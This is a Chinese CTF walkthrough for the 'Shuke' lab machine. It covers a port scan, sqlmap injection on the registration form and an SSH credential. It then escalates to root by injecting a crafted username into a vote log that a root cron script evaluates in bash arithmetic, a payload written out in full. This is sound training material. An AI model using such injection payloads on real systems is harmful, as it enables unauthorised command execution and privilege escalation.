靶机：Shuke
作者：群主 (QQ: 1045670921)
靶机ID: 844
系统：Linux
难度：Baby
# user
先扫描
```bash
PORT     STATE SERVICE
22/tcp   open  ssh
80/tcp   open  http
8000/tcp open  http-alt
```
登录查看
有注册页面，先注册
注册成功后发现界面好像可以投票，但是只能够投一票
看他的描述，应该是投票投到第一名就行了
查看一下之前抓的包
一个账号能够投票一次，但是这个也没有什么漏洞点啊
只是纯粹的爆破，但是应该不是这个样子的
一个个尝试sqlmap注入，发现在register的注册的username可以爆破
直接sqlmap爆破
爆破完成直接找到第一名的用户名密码登录上去就行了
SSH 账号：`shuke`　密码：`3n8i138Yw81xi3BWBmzv`
# root
查看组的时候出现了问题
groups不是只有一个
```bash
shuke@shuke:~$ groups
shuke ballot
```
说明这个ballot一定有点用
看一下这个都有什么文件
```bash
shuke@shuke:~$ find / -xdev -group ballot 2>/dev/null
/var/log/ballot
/var/log/ballot/votes.log
```
2>/dev/null是把保存引进一个不存在的文件夹，简而言之就是忽略报错
看见了地址，直接打开对应文件夹
```
shuke@shuke:~$ ls -la /var/log/ballot
total 12
drwxr-s--- 2 www-data ballot 4096 Dec  5 08:01 .
drwxr-xr-x 9 root     root   4096 Dec  7 01:40 ..
-rw-rw---- 1 www-data ballot 2301 Dec  7 00:22 votes.log
```
看见了这个文件可以写，那么下一步就是找一下什么东西能够写这个路径下的文件
```
shuke@shuke:~$ grep -rln "votes.log\|/var/log/ballot" /etc /opt /usr/local /usr/lib/systemd 2>/dev/null
/opt/ballot/stats.sh
```
选项	全称	作用
-r	--recursive	递归搜索子目录
-l	--files-with-matches	只输出文件名（不打印匹配的那一行内容）
-n	--line-number	显示匹配行的行号
直接在文件夹下面搜索字符串里面有这个命令的文件
发现了这个文件，然后直接打开看一下
```
#!/bin/bash
LOG=/var/log/ballot/votes.log
total=0
while IFS="|" read -r ts user amount target; do
    total=$(( amount + total))
done < "$LOG"
echo "$total" > /opt/ballot/stats.txt
```
嗯？
我好像能web直接提权？
那我就要玩花的了
```
2026-12-07 07:30:27 | w | a[$(...)] | 1 | champion
      ts            user   amount    target(剩下的全归它)
```
日志格式已经分析完了，所以只要用户名里面出现|，它后面的东西就能够自动变成amount
我们需要的是控制用户名
bash 的算术求值有两条容易忽略的规则：
1. `$(( x ))` 里如果 `x` 是变量，会**把变量的值当表达式再解析一遍**（递归求值）；
2. 数组下标 `arr[表达式]` 里的表达式允许 `$( )` 命令替换。
所以直接搞一个特殊的用户名
```
w|a[$(cat /root/root.txt > /var/www/html/zz_r.txt)]
```
好了，上传，然后登录这个账号上去投一票触发命令执行就行了
注意要等1分钟
之后直接访问zz_r.txt就行了